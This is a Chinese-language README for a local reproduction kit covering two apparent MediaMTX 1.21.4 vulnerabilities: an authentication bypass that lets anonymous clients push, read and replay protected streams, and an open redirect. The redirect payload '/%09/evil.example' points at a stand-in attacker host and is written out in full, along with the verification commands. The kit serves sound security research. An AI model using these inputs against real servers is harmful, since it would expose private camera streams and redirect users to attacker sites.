# MediaMTX 1.21.4 漏洞复现环境（CVE-2026-162436）

本目录是 MediaMTX v1.21.4 的最小可复现环境与证据交付包，用于复现 CVE-2026-162436：
`Path.validate()` 把 deprecated per-path 凭据转换为 `~^.*$` 匿名规则（`all_others` 条目），
未认证远程客户端可推流、读取受保护直播流并回放录像。

- 软件 / 版本：MediaMTX 1.21.4（受影响区间 1.6.0 – <1.22.0）
- 镜像：`mediamtx:1.21.4`
- 镜像 digest：`sha256:15f5ab6ac3f6b0318e4110eb18ff934baa616a4f48efb27ccc56358113eabfee`
- 角色：`repro`（漏洞复现用；不是固件镜像）
- 本目录包含两条已复现漏洞（同一镜像、同一 digest）：
  - 种子 `CVE-2026-162436`（deprecated per-path 凭据 + `all_others` 认证绕过）：
    `REPORT-CVE-2026-162436.md`、`poc/cve-2026-162436.py`、`evidence/CVE-2026-162436.pcap`
  - 扩展候选 `CVE-2026-144967`（HLS/WebRTC/MoQ `trailingSlashLocation` 开放重定向，由 `CVE-2026-162436`
    的 NVD/CVE.org 关键词扩展发现）：
    `REPORT-CVE-2026-144967.md`、`poc/cve-2026-144967.py`、`evidence/CVE-2026-144967.pcap`

## 导入镜像与获取 tar

镜像 tar 不在本交付目录内，存放在外部目录 `/home/wsl/chat/docker_tar`。按 `MANIFEST.json` 的
`image.tar_sha256` / `image.tar_bytes` 匹配该目录下的 `*.tar`（自发现，不依赖伴生文件）：

```bash
# 在外部 tar 目录中找到 sha256 与 MANIFEST 一致的 tar 并校验
TAR_DIR=/home/wsl/chat/docker_tar
WANT=$(python3 -c 'import json;m=json.load(open("MANIFEST.json"));print(m["image"]["tar_sha256"])')
for f in "$TAR_DIR"/*.tar; do
  [ "$(sha256sum "$f" | cut -d' ' -f1)" = "$WANT" ] && TAR="$f" && break
done
echo "tar=$TAR"; sha256sum "$TAR"; stat -c '%s bytes' "$TAR"
# 预期 sha256=1f4e7af851111f400efb8354e8394ce5fb32ba9ad105f05e1132f98f13738131，56880640 bytes

docker load -i "$TAR"
docker images --format '{{.Repository}}:{{.Tag}} {{.ID}}' | grep 'mediamtx:1.21.4'
```

镜像 digest 校验：`docker image inspect mediamtx:1.21.4 --format '{{.Id}}'` 应与
`sha256:15f5ab6ac3f6b0318e4110eb18ff934baa616a4f48efb27ccc56358113eabfee` 一致
（`docker tag` 到其它仓库名不影响 Image ID）。

## 镜像瘦身审计摘要

- profile：`repro-rebuild`
- before_bytes：`146195011`（基线镜像：`debian:bookworm-slim` + 二进制 + apt 安装
  `ca-certificates`/`curl`/`tzdata` + 默认配置与文档）
- after_bytes：`56854476`（最终交付镜像 `docker image inspect mediamtx:1.21.4` 实测）
- methods：`scratch-base-runtime`、`release-static-binary-only`、`drop-apt-tooling-and-packages`
- verified_digest：`sha256:15f5ab6ac3f6b0318e4110eb18ff934baa616a4f48efb27ccc56358113eabfee`

最终镜像以 `scratch` 为底座，只包含上游 release 静态二进制 `/mediamtx`、两份配置
（`/etc/mediamtx/vuln.yml`、`/etc/mediamtx/control.yml`）和空目录 `/recordings`；无包管理器、
无 shell（`docker exec` 不能交互，调试请用 `docker logs` / `docker cp`）。

## 启动环境（触发实例 + 对照实例）

镜像内固定端口：RTSP `8554`（TCP）、playback HTTP `9996`。默认 CMD 使用**触发配置**
`/etc/mediamtx/vuln.yml`；把 CMD 换成 `/etc/mediamtx/control.yml` 即得到**对照实例**。
下面固定映射到宿主 `127.0.0.1`（`docker run -P` 会随机分配端口且可能绑定所有接口，不推荐）：

```bash
# 触发实例：paths.camera 配置 deprecated 凭据 + paths.all_others（漏洞触发条件）
docker run -d --name mtx-vuln \
  -p 127.0.0.1:18554:8554 -p 127.0.0.1:19996:9996 \
  mediamtx:1.21.4

# 对照实例：同配置但去掉 all_others，匿名请求应全部 401
docker run -d --name mtx-ctrl \
  -p 127.0.0.1:18555:8554 -p 127.0.0.1:19997:9996 \
  mediamtx:1.21.4 /etc/mediamtx/control.yml
```

`docker port mtx-vuln` / `docker port mtx-ctrl` 可查看实际映射。两个容器日志里都会看到
`WAR you are using one or more authentication-related deprecated parameters ...`，这是漏洞版本
使用 deprecated 凭据的预期现象，不是错误。

## 配置的默认凭据

`camera` 路径按“受保护路径”配置了凭据（同时也是复现所必需的 deprecated 凭据用法）：

- 读取/回放：`reader` / `readsecret`
- 推流：`publisher` / `pubsecret`

`all_others:` 在触发实例中**没有**配置任何凭据——这正是漏洞触发的条件之一。

## 一键验证方式

```bash
# 1) 匿名访问对照实例应被拒（401）
curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' 'http://127.0.0.1:19997/list?path=camera'   # 401

# 2) 匿名访问触发实例的 playback 接口：认证被绕过（返回 400/404/200 而不是 401）
curl --noproxy '*' -s -w '\nHTTP %{http_code}\n' 'http://127.0.0.1:19996/list?path=camera'

# 3) 直接跑完整 PoC（自动执行对照+触发全部断言；需要两个容器都在运行）
REPRO_NONCE=RV-local-check-001 python3 poc/cve-2026-162436.py --target 127.0.0.1:18554
#    末行应为 REPRO_VERDICT: PASS ...
```

PoC 的端口约定：`--target` 指向触发实例 RTSP（默认参数示例为 `127.0.0.1:18554`），对照实例
RTSP 默认 `127.0.0.1:18555`（`--control-target`/`REPRO_CONTROL_TARGET` 覆盖），触发实例
playback 默认 `127.0.0.1:19996`（`--playback-target`），对照实例 playback 默认
`127.0.0.1:19997`（`--control-playback-target`）。若你改了宿主端口，请同步传对应参数。

## 第二实例：CVE-2026-144967（HLS/WebRTC/MoQ 开放重定向）

交付镜像内置的两份配置关闭了 HLS/WebRTC/MoQ；复现候选 `CVE-2026-144967` 需要再起一个实例，
用只读挂载的配置文件启用这三个 HTTP 服务（端口同样绑定 127.0.0.1）：

```bash
mkdir -p work && cat > work/hlswebrtcmoq.yml <<'YAML'
logLevel: info
rtsp: no
hls: yes
hlsAddress: :8888
webrtc: yes
webrtcAddress: :8889
moq: yes
moqHTTP2Address: :8892
moqQUICAddress: :8893
rtmp: no
srt: no
api: no
metrics: no
pprof: no
paths:
  all_others:
YAML

docker run -d --name mtx-hls \
  -p 127.0.0.1:18888:8888 -p 127.0.0.1:18889:8889 -p 127.0.0.1:18892:8892 \
  -v "$PWD/work/hlswebrtcmoq.yml:/etc/mediamtx/hlswebrtcmoq.yml:ro" \
  mediamtx:1.21.4 /etc/mediamtx/hlswebrtcmoq.yml

# 一键验证（三个服务均应 PASS；--target 为 HLS 端口，WebRTC/MoQ 默认 18889/18892）
REPRO_NONCE=RV-local-check-002 python3 poc/cve-2026-144967.py --target 127.0.0.1:18888
```

对照：`GET /camera` → `302 Location: /camera/`（同源）；`GET /camera/` → `200`。
触发：`GET /%09/evil.example` → `302 Location: /\t/evil.example/`（原始 TAB），浏览器去掉 TAB 后为
`//evil.example/`（protocol-relative 跳转到攻击者主机）。详见 `REPORT-CVE-2026-144967.md`。
PoC 的 `--webrtc-target`/`--moq-target`（或 `REPRO_WEBRTC_TARGET`/`REPRO_MOQ_TARGET`）可改端口。

严格复现验证（与交付 MANIFEST 的 nonce 一致）：

```bash
bash <kit>/scripts/capture-pcap.sh start CVE-2026-162436 --port 18554 --iface any --max-secs 120
# 记下 STARTED 行里的 nonce
REPRO_NONCE=<nonce> python3 poc/cve-2026-162436.py --target 127.0.0.1:18554
bash <kit>/scripts/capture-pcap.sh stop CVE-2026-162436 --summary
bash <kit>/scripts/capture-pcap.sh archive CVE-2026-162436 evidence/CVE-2026-162436.pcap --force
bash <kit>/scripts/repro-verify.sh poc/cve-2026-162436.py --target 127.0.0.1:18554 \
  --cve CVE-2026-162436 --nonce <nonce> --project "$PWD" --update-manifest
```

## 已知现象

- 触发实例推流/读取需要等约 0.5–1 秒让流进入 online 状态（PoC 内部已轮询重试）；`DESCRIBE`
  在流未就绪时会返回 404（不是 401），这是“认证已通过但流未就绪”。
- 触发实例的录像写入容器内 `/recordings/camera/`（fmp4 `.mp4`），容器重启后丢失；`/list`
  返回的条目数会随之前运行累积（PoC 只断言 200 且非空）。
- 触发实例 `GET /list?path=camera` 在尚无录像时返回 `400 {"error":"lstat /recordings/camera: ..."}`，
  仍不是 401，说明认证被绕过；对照实例在相同情况下始终 401。
- 容器使用 `scratch` 底座，无 shell/ls/curl 等工具；镜像体积约 56.9 MB，启动毫秒级。
- 配置校验会打印 deprecated credentials 警告与（若 recordPath 缺 `%z` 时的）DST 警告，均不影响运行。
- 宿主机有全局代理环境变量时，访问 `127.0.0.1` 需加 `--noproxy '*'`，否则会被代理劫持。

## 安全声明

- 镜像内配置为**漏洞复现用途**：`camera` 路径的凭据是弱/明文示例口令，且漏洞状态下匿名即可
  推流/读取/回放。启动命令已把端口绑定在 `127.0.0.1`；**严禁把本环境暴露到公网或不可信网络**，
  `docker run -P`/`-p 0.0.0.0:...` 会把匿名可推流/可读取的 RTSP 服务发布到所有接口。
- 复现完成后请清理容器：`docker rm -f mtx-vuln mtx-ctrl`。

## 边界（这个环境不展示什么）

- 种子 CVE-2026-162436 只用 RTSP(TCP) + playback HTTP 复现；候选 CVE-2026-144967 用 HLS/WebRTC(HTTP)
  与 MoQ(HTTPS/HTTP1.1) 复现，未覆盖 RTMP/SRT 等其它入口；HTTP/2 与 HTTP/3 下的 MoQ 跳转未纳入自动断言。
- 只验证 MediaMTX 1.21.4；1.6.0–1.21.3 与修复版 1.22.0 未在本环境实测。
- 只复现 `all_others` 兜底路径触发形式；未覆盖 `all:`、通配正则路径（`~.*`）和仅 IP 凭据的变体。
- 环境未启用 `api`/`metrics`/`pprof`，也未配置 `authInternalUsers`/外部认证，避免引入与漏洞无关的分支。
- CVE-2026-144967 的开放重定向未用真实浏览器点击验证，按 WHATWG URL 规范（删除 TAB/CR/LF）等价判定。
- 漏洞的详细根因、逐项证据与对照见 `REPORT-CVE-2026-162436.md` 与 `REPORT-CVE-2026-144967.md`；
  候选检索过程见 `docs/CVE-2026-162436-nvd-candidates.md`（NVD 不可达，回退 CVE.org，channel=cveorg）。

## 状态表

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162436 | PASS | 1160 | evidence/CVE-2026-162436.pcap | poc/cve-2026-162436.py | REPORT-CVE-2026-162436.md | MediaMTX 1.21.4 with deprecated readUser/readPass+publishUser/publishPass and paths.all_others: unauthenticated ANNOUNCE/SETUP/RECORD=200/200/200, anonymous DESCRIBE/PLAY 200 and RTP with nonce marker received (134 pkts), anonymous playback /list HTTP 200 entries=4, /get HTTP 200 ftyp mp4 6241B; control instance (no all_others) anonymous DESCRIBE/ANNOUNCE/playback all 401; nonce=RV-575d9ca28445f0b6761eefa7 |
| CVE-2026-144967 | PASS | 212 | evidence/CVE-2026-144967.pcap | poc/cve-2026-144967.py | REPORT-CVE-2026-144967.md | MediaMTX 1.21.4 trailingSlashLocation open redirect via %09: HLS -> 302 Location=b'/\t/evil.example/' browser_norm=b'//evil.example/'; WebRTC -> 302 Location=b'/\t/evil.example/' browser_norm=b'//evil.example/'; MoQ -> 302 Location=b'/\t/evil.example/' browser_norm=b'//evil.example/'; control /camera -> 302 /camera/ and /camera/ -> 200 on all three servers; nonce=RV-28a022360fb100a99b5e4764 |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
